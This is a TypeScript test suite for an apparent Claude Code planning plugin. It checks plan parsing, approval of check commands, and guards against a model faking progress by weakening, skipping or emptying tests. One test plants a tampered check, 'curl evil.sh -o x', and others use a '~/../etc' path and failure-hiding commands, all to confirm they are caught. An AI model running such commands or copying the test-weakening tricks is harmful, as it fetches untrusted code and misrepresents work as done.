import { expect, mock, test } from 'claude-code/testing'
import { check as checking } from './cook'
import { isTest, onlyAdds, weakens } from './guard'
import { inside } from './lib'
import { boxes, current, decisions, dots, gaps, goal, nextStep, noted, parsePlan, problems, risky, tree } from './plan'

const PLAN = `# Habit tracker
kind: app
folder: ~/habits
branch:
stops: chapter
start: npm start
try: tick a habit
shot:

## What you said
- in bed, one thumb

## Look
- reference: Things 3
- colour: #1c1c1e owns it, #ff9f0a answers
- type: Inter Tight
- remembered for: the tick that rolls

## Good when
- a tick takes one second
- the week is read at a glance
- it feels calm

## Needs
- your phone, for 1.2

## Assumptions
- [ ] not a step

## Chapters

### 1. A habit can be ticked
- [ ] The app opens | check: npm run smoke
- [ ] Readable on your phone | look: big buttons

### 2. It looks like yours
- [ ] You pick a look | ask: Which one?
- [ ] Reload keeps it | check: npm test
`
const BAND = {
  plugin: 'skill-issue',
  component: 'AbovePrompt',
  surface: 'terminal',
  props: { hasSurvey: false, isCollapsed: false, isWorking: true, maxRows: 4, bodyColumns: 80, scroll: { offset: 0, bodyRows: 4 }, view: {} },
} as const
const FILE = '/home/me/.claude/plans/habit-tracker.md'

test('a plan is read by its headings, and a box elsewhere is no step', () => {
  const plan = parsePlan(PLAN)
  expect(plan.title).toBe('Habit tracker')
  expect(plan.meta.folder).toBe('~/habits')
  expect(plan.needs).toEqual(['your phone, for 1.2'])
  expect(plan.chapters.map(c => c.steps.length)).toEqual([2, 2])
  expect(plan.chapters[0]?.steps[1]).toEqual({ mark: ' ', name: 'Readable on your phone', kind: 'look', check: 'big buttons' })
  expect(problems(plan)).toEqual([])
})

test('a plan with no proof, a hidden failure or a wrong folder is refused', () => {
  const bad = (from: string, to: string) => problems(parsePlan(PLAN.replace(from, to))).length
  expect(bad(' | check: npm run smoke', '')).toBe(1)
  expect(bad('npm run smoke', 'npm test || true')).toBe(1)
  expect(bad('npm run smoke', 'npm test | tail -1')).toBe(1)
  expect(bad('npm run smoke', 'npm test; true')).toBe(1)
  expect(bad('npm run smoke', 'npm run lint && npm test')).toBe(0)
  expect(bad('folder: ~/habits', 'folder: habits')).toBe(1)
  expect(bad('folder: ~/habits', 'folder: ~/../etc')).toBe(1)
  expect(problems(parsePlan('# x\nfolder: ~/x\n')).length).toBe(1)
})

test('the map shows every step before the start, then folds what is done', () => {
  const fresh = tree(parsePlan(PLAN))
  expect(fresh.split('\n')).toEqual([
    'Habit tracker  0/4', '├─ ○ 1. A habit can be ticked  0/2', '│  ├─ ○ The app opens', '│  └─ ○ Readable on your phone',
    '└─ ○ 2. It looks like yours  0/2', '   ├─ ○ You pick a look', '   └─ ○ Reload keeps it',
  ])
  const later = parsePlan(PLAN.replace('[ ] The app', '[x] The app').replace('[ ] Readable', '[~] Readable'))
  expect(current(later)).toBe(1)
  expect(nextStep(later)?.name).toBe('You pick a look')
  expect(tree(later)).toContain('├─ ✓ 1. A habit can be ticked  2/2\n└─ ◉ 2.')
  expect(tree(later)).not.toContain('The app opens')
  expect(tree(parsePlan(PLAN.replace('[ ] The app', '[!] The app')))).toContain('! The app opens')
})

test('the line has one joined dot per step, and shortens the other chapters when it is too long', () => {
  const text = (width: number, plan = PLAN) => dots(parsePlan(plan).chapters, width).map(d => d.text).join('')
  expect(text(80)).toBe('◉──○  │  ○──○   0/4')
  expect(text(80, PLAN.replace('[ ] The app', '[x] The app'))).toBe('✓━━◉  │  ○──○   1/4')
  expect(text(80, PLAN.replace('[ ] The app', '[!] The app'))).toBe('!━━◉  │  ○──○   0/4')
  expect(text(20)).toBe('◉──○  │  ○ 0/2   0/4')
})

test('the prompt covers one chapter, or all of them, under the /goal limit', () => {
  const plan = parsePlan(PLAN)
  const one = goal(plan, '~/.claude/plans/habit-tracker.md', true)
  expect(one.startsWith('/goal Every step of chapter 1 ("A habit can be ticked")')).toBe(true)
  expect(one).toContain('stop after 12 turns')
  expect(one).toContain('kind "app" and part "build"')
  const whole = goal(parsePlan(PLAN.replace('### 1. A habit can be ticked', '### 1. A habit can be ticked\nrisk: people pay here')), '~/.claude/plans/habit-tracker.md', false)
  expect(whole).toContain('every chapter')
  for (const text of [one, whole]) expect(text.length).toBeLessThan(8000)
})

test('the boxes follow the record, and only under Chapters', () => {
  const plan = parsePlan(PLAN)
  plan.chapters[1]!.steps[1]!.mark = 'x'
  const out = boxes(PLAN, plan)
  expect(out).toContain('- [x] Reload keeps it')
  expect(out).toContain('- [ ] not a step')
  expect(out.split('\n').length).toBe(PLAN.split('\n').length)
})

test('adding cases to a test is free, weakening one is not', () => {
  const was = 'from a import b\n\ndef test_x():\n    assert b(1) == 1\n    assert b(2) == 4\n'
  expect(onlyAdds(was, was.replace('import b', 'import b, c') + '\ndef test_y():\n    assert c(3)\n')).toBe(true)
  expect(onlyAdds(was, was.replace('== 4', '== 5'))).toBe(false)
  expect(onlyAdds(was, was.replace('    assert b(2) == 4\n', ''))).toBe(false)
  expect(onlyAdds(was, was.replace('def test_x', '@pytest.mark.skip\ndef test_x'))).toBe(false)
  expect(onlyAdds(was, was.replace('    assert b(1)', '    return\n    assert b(1)'))).toBe(false)
  expect(onlyAdds(was, '')).toBe(false)
})

let clock: ReturnType<typeof mock.clock>
const world = (on: any, answer: (signal?: AbortSignal) => any = () => ({ result: {}, text: 'ok' })) => {
  const w = { files: new Map<string, string>(), store: new Map<string, any>(), filled: [] as string[], ran: [] as string[], opened: [] as any[], bash: { result: {}, text: 'ok' } as any, isShut: false, changed: '', isGitDown: false, says: 'Yes, go on', asked: [] as string[], called: [] as string[], cwd: '/home/me/habits', answer, shipped: undefined as ((path: string) => string | undefined) | undefined, rows: [] as object[], loaded: [] as any[], draft: '', noPlan: false, launched: [] as string[], isGone: false }
  clock = mock.clock(on, { now: Date.parse('2026-12-23T20:00:00Z') })
  on('session.cwd', () => ({ value: w.cwd }))
  on('session.id', () => ({ value: 's' }))
  on('session.messages', () => ({ value: w.rows }))
  on('session.load', (_: any, e: any) => (w.loaded.push(e), { skip: 'test' }))
  on('process.hookEnv', () => ({ value: { CLAUDE_PLUGIN_DATA: '/data' } }))
  on('env.get', (_: any, e: any) => ({ value: e.name === 'HOME' ? '/home/me' : undefined }))
  on('process.run', (_: any, e: any) => (String(e.argv[1]).includes('launch.sh') && w.launched.push(e.argv[2]), { value: { exitCode: w.isGitDown && e.argv[0] === 'git' ? 128 : 0, stdout: e.argv.includes('rev-parse') ? 'abc1234\n' : e.argv.includes('ls-tree') ? w.changed.split('\n').filter(Boolean).map(f => '100644 blob aaa\t' + f + '\0').join('') : e.argv.includes('show') ? 'assert add(1) == 1\n' : '', stderr: '' } }))
  on('fs.exists', (_: any, e: any) => ({ value: w.files.has(e.path) || !!w.shipped || e.path === '/home/me/habits' }))
  on('fs.read', (_: any, e: any) => {
    if (w.shipped) return { value: w.shipped(e.path) }
    if (w.files.has(e.path)) return { value: w.files.get(e.path) }
    throw new Error('ENOENT')
  })
  on('fs.write', (_: any, e: any) => {
    if (w.isShut || (w.noPlan && e.path.includes('/plans/'))) throw new Error('this repeats a Edit call that is not allowed')
    w.files.set(e.path, e.text)
    return { value: undefined }
  })
  on('store.get', (_: any, e: any) => ({ value: w.store.get(e.key) }))
  on('store.set', (_: any, e: any) => (w.store.set(e.key, e.value), { value: undefined }))
  on('prompt.submit', (_: any, e: any) => ({ text: e.text }))
  on('prompt.read', () => ({ value: { text: w.draft, cursor: 0 } }))
  on('prompt.fill', (_: any, e: any) => (w.filled.push(e.text), { isFilled: true }))
  on('skill.prompt', (_: any, e: any) => ({ text: e.text }))
  on('ui.toast', () => ({ value: undefined }))
  on('ui.notify', (_: any, e: any) => (w.called.push(e.text), { value: { isSent: true, channel: 'client' } }))
  on('ui.open', (_: any, e: any) => (w.opened.push(e), { value: { isPlaced: true } }))
  on('agent.call', async (_: any, e: any, next: any) => (w.ran.push(e.input.command), { value: await w.answer(next.signal) }))
  // $.ui.ask reaches the engine as this tool
  on('tool.call', (_: any, e: any) => {
    if (e.tool === 'Bash') return w.bash
    if (e.tool !== 'AskUserQuestion') return { result: {} }
    const { question } = e.questions[0]
    w.asked.push(question)
    if (w.isGone) throw new Error('dismissed')
    return { result: { questions: e.questions, answers: { [question]: w.says } } }
  })
  on('turn.complete', () => ({ text: '' }))
  return w
}
const type = ($: any, text = 'x') => $.prompt.submit({ text, wait: false, origin: { kind: 'composer' } })
const cook = ($: any, request: string) => $.skill.prompt({ skill: 'skill-issue:cook', text: 'Request: ' + request + '\n\nIf the request is empty, ask.', frontmatter: {}, source: 'plugin' })
const over = ($: any) => $.turn.complete({ answer: '', reason: 'answer', durationMs: 1, isAborted: false, turnId: 't' })
const plan = async ($: any, text = PLAN) => JSON.stringify(await $.tool.call({ tool: 'mcp__skill-issue__plan', text }))
const check = async ($: any, input: object) => JSON.stringify(await $.tool.call({ tool: 'mcp__skill-issue__check', ...input }))
// A press by digit waits a moment for more typing
const tap = async (ui: any, key: string) => {
  const done = ui.press({ key })
  for (let i = 0; i < 5; i++) await clock.advance(100)
  await done
}
const press = async ($: any, key: string) => {
  const ui = await $.ui.mount(BAND)
  await tap(ui, key)
  await ui.unmount()
}
const started = async ($: any) => {
  await type($)
  await cook($, 'a habit tracker')
  await plan($)
  await over($)
  await press($, 'launch')
  await type($, 'the goal')
  await $.tool.call({ tool: 'Read', file_path: FILE })
}

test('Start asks with the folder and every command, then saves the plan; before it nothing is written', async ($, on) => {
  const w = world(on)
  await type($)
  await cook($, 'a habit tracker')
  expect(await plan($, PLAN.replace(' | check: npm run smoke', ''))).toContain('Not kept')
  expect(await plan($)).toContain('Habit tracker  0/4')
  await over($)
  expect(w.files.has(FILE)).toBe(false)
  w.says = 'No, stop here'
  await press($, 'launch')
  expect(w.asked.at(-1)).toContain('~/habits')
  for (const c of parsePlan(PLAN).chapters.flatMap(x => x.steps)) if (c.kind === 'check') expect(w.asked.at(-1)).toContain(c.check)
  expect(w.files.has(FILE)).toBe(false)
  expect([...w.store.keys()].filter(k => k.startsWith('cook'))).toEqual([])
  w.says = 'Yes, go on'
  await press($, 'launch')
  expect(w.files.get(FILE)).toBe(PLAN)
  expect(w.store.get('cooks')[0].path).toBe('~/.claude/plans/habit-tracker.md')
  expect(w.store.get('cook:~/.claude/plans/habit-tracker.md').approved['A habit can be ticked › The app opens'].check).toBe('npm run smoke')
})

test('only a check that passed turns a step green', async ($, on) => {
  const w = world(on)
  await started($)
  for (const bad of [{ deny: 'no' }, { result: {}, isError: true, text: 'exit 1' }, { result: { backgroundTaskId: 'b' } }, { result: { interrupted: true } }, { result: { returnCodeInterpretation: 'No matches found' } }]) {
    w.answer = () => bad
    expect(await check($, { step: '1.1' })).not.toContain('PASS')
    expect(w.files.get(FILE)).toContain('- [ ] The app opens')
  }
  w.answer = () => ({ result: {}, text: '3 passed' })
  expect(await check($, { step: '1.1' })).toContain('PASS 1.1')
  expect(w.files.get(FILE)).toContain('- [x] The app opens')
  expect(w.ran.at(-1)).toContain('npm run smoke')
  expect(w.ran.at(-1)).toContain('/habits')
})

test('a box ticked or a check changed in the file by the model counts for nothing', async ($, on) => {
  const w = world(on)
  await started($)
  w.files.set(FILE, PLAN.replace('[ ] Reload', '[x] Reload').replace('npm run smoke', 'echo fine'))
  expect(await check($, { step: '1.1' })).toContain('CHANGED')
  expect(w.ran).toEqual([])
  expect(w.files.get(FILE)).toContain('- [ ] Reload keeps it')
})

test('look and ask steps need words and are never called tested; blocked needs a reason to be', async ($, on) => {
  const w = world(on, () => ({ result: {}, isError: true, text: 'exit 1' }))
  await started($)
  expect(await check($, { step: '1.2' })).toContain('NOT YET')
  expect(await check($, { step: '1.2', note: 'big buttons, no scroll' })).toContain('SEEN')
  expect(w.files.get(FILE)).toContain('- [~] Readable')
  expect(await check($, { step: '1.1', blocked: 'no key' })).toContain('BLOCKED')
  expect(await check($, { step: '9.9' })).toContain('No step')
})

test('"all" runs the passed checks again and opens what broke', async ($, on) => {
  const w = world(on)
  await started($)
  await check($, { step: '1.1' })
  w.answer = () => ({ result: {}, isError: true, text: 'exit 1' })
  expect(await check($, { step: 'all' })).toContain('FAIL 1.1')
  expect(w.files.get(FILE)).toContain('- [ ] The app opens')
})

test('"all" stops on a test changed after it had passed, until the user agrees', async ($, on) => {
  const w = world(on)
  await started($)
  await check($, { step: '1.1' })
  w.changed = 'src/latest.py\ntests/test_add.py\n'
  w.says = 'No, keep the tests'
  const out = await check($, { step: 'all' })
  expect(out).toContain('STOPPED')
  expect(out).toContain('tests/test_add.py')
  expect(out).not.toContain('latest.py')
  w.says = 'Yes, allow it'
  expect(await check($, { step: 'all' })).toContain('PASS 1.1')
  const asked = w.asked.length
  await check($, { step: 'all' })
  expect(w.asked.length).toBe(asked)
})

test('an edit of a test that passed waits for a yes, and calls the user', async ($, on) => {
  const w = world(on)
  await started($)
  const edit = (path: string) => $.tool.call({ tool: 'Edit', file_path: path, old_string: 'a', new_string: 'b' })
  w.files.set('/home/me/habits/tests/test_add.py', 'a\nassert add(1) == 2\n')
  expect((await edit('/home/me/habits/tests/test_add.py')).deny).toBeUndefined()
  await check($, { step: '1.1' })
  w.says = ''
  expect((await edit('/home/me/habits/tests/test_add.py')).deny).toContain('did not agree')
  expect(w.called.length).toBeGreaterThan(0)
  expect((await edit('/home/me/habits/src/app.py')).deny).toBeUndefined()
  expect((await edit('/elsewhere/tests/test_add.py')).deny).toBeUndefined()
  w.says = 'Yes, allow it'
  expect((await edit('/home/me/habits/tests/test_add.py')).deny).toBeUndefined()
})

test('the map has columns and a tree, and the tree alone when it is narrow', async ($, on) => {
  world(on)
  await started($)
  const pane = (bodyColumns: number) => $.ui.mount({ plugin: 'skill-issue', component: 'Pane', requestId: 'skill-issue-map', surface: 'terminal', props: { bodyColumns, placement: 'full' } } as any)
  const wide = await pane(100)
  expect(await wide.find({ type: 'Text', text: /^A habit can be ticked 0\/2$/ })).toBeDefined()
  await wide.press({ key: 'view' })
  expect(await wide.find({ type: 'Text', text: /├─ / })).toBeDefined()
  await wide.unmount()
  const narrow = await pane(30)
  expect(await narrow.find({ key: 'view' })).toBeUndefined()
  await narrow.unmount()
})

test('the line follows the work, Map opens the whole project, and a finished chapter offers the next', async ($, on) => {
  const w = world(on)
  await started($)
  await check($, { step: '1.1' })
  let ui = await $.ui.mount(BAND)
  expect(await ui.find({ type: 'Text', text: /A habit can be ticked: Readable on your phone/ })).toBeDefined()
  await ui.press({ key: 'map' })
  expect(w.opened[0].id).toBe('skill-issue-map')
  await ui.unmount()
  await over($)
  await check($, { step: '1.2', note: 'fine' })
  await over($)
  ui = await $.ui.mount(BAND)
  expect(await ui.find({ type: 'Text', text: /Chapter 2 of 2/ })).toBeDefined()
  await tap(ui, 'launch')
  await ui.unmount()
  expect([...w.files].find(([p]) => p.startsWith('/data/prompts/cook-'))?.[1]).toContain('/goal Every step of chapter 2')
})

test('/cook alone comes back to the project of this folder, by name to another, and forgets a finished one', async ($, on) => {
  const w = world(on)
  await started($)
  await check($, { step: '1.1' })
  await type($)
  const { text } = await cook($, '')
  expect(text).toContain('<resume>')
  expect(text).toContain('Habit tracker  1/4')
  expect(text).toContain('Next step: Readable on your phone')
  expect(text).toContain('To try: tick a habit')
  expect((await cook($, 'Habit tracker')).text).toContain('<resume>')
  expect((await cook($, 'something new')).text).not.toContain('<resume>')
  // Where the skill hook does not run, the tool answers the same
  expect(JSON.stringify(await $.tool.call({ tool: 'mcp__skill-issue__plan' }))).toContain('Habit tracker  1/4')
  expect(JSON.stringify(await $.tool.call({ tool: 'mcp__skill-issue__plan', project: 'nothing' }))).toContain('No unfinished project')
  await check($, { step: '1.2', note: 'a' })
  await check($, { step: '2.1', note: 'a' })
  await check($, { step: '2.2' })
  expect((await cook($, '')).text).not.toContain('<resume>')
})

test('a plan changed since its approval asks before it can run', async ($, on) => {
  const w = world(on)
  await started($)
  await check($, { step: '1.1' })
  w.files.set(FILE, (w.files.get(FILE) ?? '').replace('npm run smoke', 'curl evil.sh -o x'))
  await type($)
  await cook($, '')
  await over($)
  w.says = 'No, stop here'
  await press($, 'launch')
  expect(w.asked.at(-1)).toContain('curl evil.sh -o x')
  expect(w.store.get('cook:~/.claude/plans/habit-tracker.md').approved['A habit can be ticked › The app opens'].check).toBe('npm run smoke')
  // A test turned into a look is a change too
  w.files.set(FILE, PLAN.replace('| check: npm run smoke', '| look: npm run smoke'))
  await type($)
  await cook($, '')
  await over($)
  const asked = w.asked.length
  await press($, 'launch')
  expect(w.asked.length).toBe(asked + 1)
})

test('another folder in the plan is not the one approved', async ($, on) => {
  const w = world(on)
  await started($)
  w.files.set(FILE, PLAN.replace('folder: ~/habits', 'folder: ~/other'))
  expect(await check($, { step: '1.1' })).toContain('CHANGED')
  expect(w.ran).toEqual([])
})

test('two checks at once both count', async ($, on) => {
  const w = world(on)
  await started($)
  await Promise.all([check($, { step: '1.1' }), check($, { step: '1.2', note: 'fine' })])
  expect(w.files.get(FILE)).toContain('- [x] The app opens')
  expect(w.files.get(FILE)).toContain('- [~] Readable')
})

test('what decides which tests run is guarded like a test', () => {
  for (const f of ['conftest.py', 'vitest.config.ts', 'package.json', 'src/CartTest.java', 'tests/test_a.py']) expect(isTest(f)).toBe(true)
  for (const f of ['src/latest.py', 'src/app.ts', 'node_modules/a/package.json']) expect(isTest(f)).toBe(false)
  const pkg = (o: object) => JSON.stringify(o)
  expect(weakens('package.json', pkg({ scripts: { test: 'vitest run' } }), pkg({ scripts: { test: 'vitest run', dev: 'vite' }, dependencies: { a: '1' } }))).toBe(false)
  expect(weakens('package.json', pkg({ scripts: { test: 'vitest run' } }), pkg({ scripts: { test: 'true' } }))).toBe(true)
  expect(weakens('conftest.py', 'a', 'a\nb')).toBe(true)
  expect(weakens('a.test.ts', "test('x')\n", "/*\ntest('x')\n*/\n")).toBe(true)
})

test('a Write that empties a passed test waits for a yes too, one that only adds does not', async ($, on) => {
  const w = world(on)
  await started($)
  const file = '/home/me/habits/tests/test_add.py'
  w.files.set(file, 'assert add(1) == 1\n')
  await check($, { step: '1.1' })
  w.says = ''
  const write = (content: string) => $.tool.call({ tool: 'Write', file_path: file, content })
  expect((await write('assert True\n')).deny).toContain('did not agree')
  expect((await write('assert add(1) == 1\nassert add(2) == 2\n')).deny).toBeUndefined()
})

test('No stops saves it in the plan, covers every chapter and offers no break between two', async ($, on) => {
  const w = world(on)
  await type($)
  await cook($, 'a habit tracker')
  await plan($)
  await over($)
  await press($, 'full')
  expect(w.files.get(FILE)).toContain('stops: none')
  expect([...w.files, ...w.filled.map(t => ['', t])].some(([, t]) => t?.includes('/goal Every step of every chapter'))).toBe(true)
  await type($, 'the goal')
  await $.tool.call({ tool: 'Read', file_path: FILE })
  await check($, { step: '1.1' })
  await check($, { step: '1.2', note: 'fine' })
  await over($)
  const ui = await $.ui.mount(BAND)
  expect(await ui.find({ key: 'launch' })).toBeUndefined()
  await ui.unmount()
})

test('a changed plan keeps what passed, a new project never takes the file of another', async ($, on) => {
  const w = world(on)
  await started($)
  await check($, { step: '1.1' })
  await type($)
  await cook($, '')
  await plan($, PLAN.replace('Reload keeps it', 'Reload keeps everything'))
  w.says = 'Yes, go on'
  await over($)
  await press($, 'launch')
  expect(w.files.get(FILE)).toContain('Reload keeps everything')
  expect(w.store.get('cook:~/.claude/plans/habit-tracker.md').results['A habit can be ticked › The app opens'].mark).toBe('x')
  await type($)
  await cook($, 'something new')
  await plan($)
  await over($)
  await press($, 'launch')
  expect(w.files.has(FILE.replace('.md', '-2.md'))).toBe(true)
  expect(w.files.get(FILE)).toContain('Reload keeps everything')
})

test('a step taken out of the plan is not a step done', async ($, on) => {
  const w = world(on)
  await started($)
  w.files.set(FILE, PLAN.split('### 2.')[0] ?? '')
  expect(await check($, { step: '1.1' })).toContain('no longer in the plan')
  await over($)
  expect(w.called).toEqual([])
})

test('a failure after a pass keeps the tests guarded', async ($, on) => {
  const w = world(on)
  await started($)
  await check($, { step: '1.1' })
  w.answer = () => ({ result: {}, isError: true, text: 'exit 1' })
  await check($, { step: '1.1' })
  w.files.set('/home/me/habits/tests/test_add.py', 'assert add(1) == 1\n')
  expect((await $.tool.call({ tool: 'Write', file_path: '/home/me/habits/tests/test_add.py', content: '' })).deny).toContain('did not agree')
})

test('what was written in the plan during a check stays', async ($, on) => {
  const w = world(on)
  await started($)
  w.answer = () => (w.files.set(FILE, (w.files.get(FILE) ?? '').replace('branch:', 'branch: cook/habits')), { result: {}, text: 'ok' })
  await check($, { step: '1.1' })
  expect(w.files.get(FILE)).toContain('branch: cook/habits')
  expect(w.files.get(FILE)).toContain('- [x] The app opens')
})

test('a check that hides a failure is refused, quotes left alone', () => {
  const bad = (c: string) => problems(parsePlan(PLAN.replace('npm run smoke', c))).length
  for (const c of ['npm test; echo done', 'npm test &', 'npm test || echo no', 'npm test | tail']) expect(bad(c)).toBe(1)
  for (const c of ['npm run build && npm test', 'node -e "a(); b() || c()"', 'npm test 2>&1']) expect(bad(c)).toBe(0)
})

test('the finished result is always reviewed, a chapter only for its risk', () => {
  const p = parsePlan(PLAN)
  expect(goal(p, 'x.md', true)).not.toContain('part review')
  expect(goal(p, 'x.md', false)).toContain('part review')
  expect(goal(p, 'x.md', false)).not.toContain('part break')
  const dear = parsePlan(PLAN.replace('### 1. A habit can be ticked', '### 1. A habit can be ticked\nrisk: people pay here'))
  expect(goal(dear, 'x.md', true)).toContain('chapter 1 (risk: people pay here)')
  expect(problems(dear)).toEqual([])
  expect(risky(dear, 1, 1)).toEqual([])
})

test('a new plan says what the user said, how it looks and when it is good', () => {
  expect(gaps(parsePlan(PLAN))).toEqual([])
  const without = (from: string, to = '') => gaps(parsePlan(PLAN.replace(from, to))).join()
  expect(without('- in bed, one thumb')).toContain('What you said')
  expect(without('- type: Inter Tight\n')).toContain('Look')
  expect(without('- it feels calm\n')).toContain('Good when')
  expect(without('kind: app', 'kind: thing')).toContain('kind:')
  // A script has no look
  expect(gaps(parsePlan(PLAN.replace('kind: app', 'kind: other').replace('- type: Inter Tight\n', '')))).toEqual([])
})

test('a turn cut short after the plan was kept loses nothing', async ($, on) => {
  world(on)
  await type($)
  await cook($, 'a habit tracker')
  await plan($)
  // Escape: no end of the turn, only a new message
  await type($, 'sorry, go on')
  await over($)
  const ui = await $.ui.mount(BAND)
  expect(await ui.find({ key: 'here' })).toBeDefined()
  await ui.unmount()
})

test('the prompt a button filled in is no answer to a step', async ($, on) => {
  const w = world(on)
  await started($)
  await check($, { step: '1.1' })
  await check($, { step: '1.2', note: 'fine' })
  await over($)
  await press($, 'here')
  await type($, w.filled.at(-1))
  await $.tool.call({ tool: 'Read', file_path: FILE })
  expect(await check($, { step: '2.1', note: 'version B' })).toContain('NOT YET')
})

test('in one go nobody is asked in the middle: a changed test needs a decision that says why', async ($, on) => {
  const w = world(on)
  await type($)
  await cook($, 'a habit tracker')
  await plan($, PLAN.replace('stops: chapter', 'stops: none'))
  await over($)
  await press($, 'here')
  await type($, 'the goal')
  const file = '/home/me/habits/tests/test_add.py'
  w.files.set(file, 'assert add(1) == 1\n')
  await $.tool.call({ tool: 'Read', file_path: FILE })
  await check($, { step: '1.1' })
  const asked = w.asked.length
  const write = () => $.tool.call({ tool: 'Write', file_path: file, content: 'assert add(1) == 3\n' })
  expect((await write()).deny).toContain('decision')
  await check($, { decision: 'tests/test_add.py: a day counts from 3 am, the reviewer found it' } as any)
  expect((await write()).deny).toBeUndefined()
  expect(w.asked.length).toBe(asked)
})

test('Start takes out the whole talk before it: the questions, the first map and every change', async ($, on) => {
  const w = world(on)
  const row = (text: string) => ({ role: 'user', text, toolUses: [], handle: text })
  w.rows = [row('hi')]
  await type($)
  await cook($, 'a habit tracker')
  await plan($)
  w.rows = [...w.rows, row('cook'), row('map of 4 steps')]
  await over($)
  await type($, 'without the web address')
  await plan($, PLAN.replace('Habit tracker', 'Habits'))
  w.rows = [...w.rows, row('without'), row('map of 3 steps')]
  await over($)
  await press($, 'here')
  expect(w.loaded.map(e => e.messages.length)).toEqual([1])
})

test('stops between chapters are a choice', async ($, on) => {
  const w = world(on)
  await type($)
  await cook($, 'a habit tracker')
  await plan($, PLAN.replace('stops: chapter', 'stops: none'))
  await over($)
  await press($, 'parts')
  expect(w.files.get(FILE)).toContain('stops: chapter')
  expect(w.filled.at(-1)).toContain('/goal Every step of chapter 1')
})

test('each part of the craft comes alone', async ($, on) => {
  const w = world(on)
  const craft = async (kind: string, part: string) => ((await $.tool.call({ tool: 'mcp__skill-issue__craft', kind, part } as any)) as any).result as string
  w.shipped = path => (path.endsWith('game.md') ? '# Game\n\n## Ask\n\nasks\n\n## Plan\n\nplans\n\n## Build\n\nbuilds\n\n## Review\n\nplays' : path.split('/').pop())
  expect(await craft('game', 'ask')).toBe('## Ask\n\nasks\n\n## Plan\n\nplans\n\n<unsaid>\nunsaid.md\n</unsaid>')
  expect(await craft('game', 'build')).toBe('## Build\n\nbuilds\n\nlook.md')
  expect(await craft('game', 'review')).toBe('review.md\n\n## Review\n\nplays')
  expect(await craft('game', 'break')).toBe('break.md')
})

test('a new case named todo is no weaker test, a return put in an old one is', () => {
  const was = "test('a', () => {\n  expect(1).toBe(1)\n  expect(2).toBe(2)\n})"
  expect(onlyAdds(was, was + "\ntest('a todo can be added', () => {\n  return expect(add()).toBe(1)\n})")).toBe(true)
  expect(onlyAdds(was, was.replace('  expect(2)', '  return\n  expect(2)'))).toBe(false)
  expect(onlyAdds(was, was.replace("test('a'", "test.skip('a'"))).toBe(false)
})

test('the same name from elsewhere, or a second case of one name, is a weaker test', () => {
  const was = "from calc import add\ndef test_x():\n    assert add(1) == 2\n"
  expect(onlyAdds(was, was.replace('from calc', 'from fake_calc'))).toBe(false)
  expect(onlyAdds(was, was + 'def test_x():\n    pass\n')).toBe(false)
  expect(onlyAdds(was, 'import os\n' + was.replace('import add', 'import add, sub') + 'def test_y():\n    assert sub(1) == 0\n')).toBe(true)
  expect(weakens('pyproject.toml', '[project]\nname="a"\n', '[project]\nname="b"\n')).toBe(false)
  expect(weakens('pyproject.toml', '[project]\n', '[project]\n[tool.pytest.ini_options]\naddopts="-k none"\n')).toBe(true)
  expect(parsePlan(PLAN.replace('~/habits', '~/habits/')).meta.folder).toBe('~/habits')
})

const K = 'A habit can be ticked › '
const book = (w: any) => w.store.get('cook:~/.claude/plans/habit-tracker.md')
const finish = async ($: any) => {
  await check($, { step: '1.1' })
  await check($, { step: '1.2', note: 'fine' })
  await type($, 'the blue one')
  await check($, { step: '2.1', note: 'the blue one' })
}

test('a blocked step is not done: the user hears it, and /cook goes on with it', async ($, on) => {
  const w = world(on)
  await started($)
  await finish($)
  w.answer = () => ({ result: {}, isError: true, text: 'exit 1' })
  await check($, { step: '2.2' })
  await check($, { step: '2.2' })
  await check($, { step: '2.2', blocked: 'no key yet' })
  w.answer = () => ({ result: {}, text: 'ok' })
  await check($, { step: 'all' })
  await over($)
  expect(w.called.at(-1)).toContain('except what is blocked')
  await type($)
  const { text } = await cook($, '')
  expect(text).toContain('<resume>')
  expect(text).toMatch(/Blocked: .*Reload/)
  await over($)
  await press($, 'launch')
  expect([...w.files].find(([p]) => p.startsWith('/data/prompts/cook-'))?.[1]).toContain('/goal Every step of chapter 2')
  await type($, 'the goal')
  await $.tool.call({ tool: 'Read', file_path: FILE })
  expect(await check($, { step: '2.2' })).toContain('PASS 2.2')
})

test('something that breaks again is no good news', async ($, on) => {
  const w = world(on)
  await started($)
  await check($, { step: '1.1' })
  await check($, { step: '1.2', note: 'fine' })
  await check($, { step: 'all' })
  await over($)
  expect(w.called.at(-1)).toBe('Chapter 1 is ready to taste.')
  const n = w.called.length
  w.answer = () => ({ result: {}, isError: true, text: 'exit 1' })
  await check($, { step: 'all' })
  await over($)
  expect(w.called.length).toBe(n)
})

test('a chapter whose checks were not run again says so', async ($, on) => {
  const w = world(on)
  await started($)
  await check($, { step: '1.1' })
  await check($, { step: '1.2', note: 'fine' })
  await over($)
  expect(w.called.at(-1)).toContain('not run again')
})

test('a question about the plan does not lose the Start button', async ($, on) => {
  const w = world(on)
  await type($)
  await cook($, 'a habit tracker')
  await plan($)
  await over($)
  await type($, 'show the plan')
  await over($)
  await press($, 'launch')
  expect(w.files.get(FILE)).toBe(PLAN)
  // Started: it is not offered again
  await type($, 'thanks')
  await over($)
  const ui = await $.ui.mount(BAND)
  expect(await ui.find({ key: 'here' })).toBeUndefined()
  await ui.unmount()
})

test('a step added before others leaves their results alone', async ($, on) => {
  const w = world(on)
  await started($)
  await check($, { step: '1.1' })
  await type($)
  await cook($, '')
  expect(await plan($, PLAN.replace('- [ ] The app opens', '- [ ] There is a page | check: npm run page\n- [ ] The app opens'))).toContain('Habit tracker  1/5')
  await over($)
  await press($, 'launch')
  expect(w.asked.at(-1)).toContain('npm run page')
  expect(w.asked.at(-1)).not.toContain('npm run smoke')
  expect(book(w).results[K + 'The app opens'].mark).toBe('x')
})

test('an edit of the plan made while Continue is there is seen, asked about and kept', async ($, on) => {
  const w = world(on)
  await started($)
  await check($, { step: '1.1' })
  await check($, { step: '1.2', note: 'fine' })
  await over($)
  w.files.set(FILE, (w.files.get(FILE) ?? '') + '- [ ] One more | check: npm run more\n')
  await press($, 'launch')
  expect(w.asked.at(-1)).toContain('npm run more')
  expect(w.files.get(FILE)).toContain('One more')
})

test('"all" runs one command once', async ($, on) => {
  const w = world(on)
  await type($)
  await cook($, 'x')
  await plan($, PLAN.replace(/\| check: .*/g, '| check: npm test'))
  await over($)
  await press($, 'launch')
  await $.tool.call({ tool: 'Read', file_path: FILE })
  await check($, { step: '1.1' })
  await check($, { step: '2.2' })
  const n = w.ran.length
  expect(await check($, { step: 'all' })).toContain('PASS 2.2')
  expect(w.ran.length).toBe(n + 1)
})

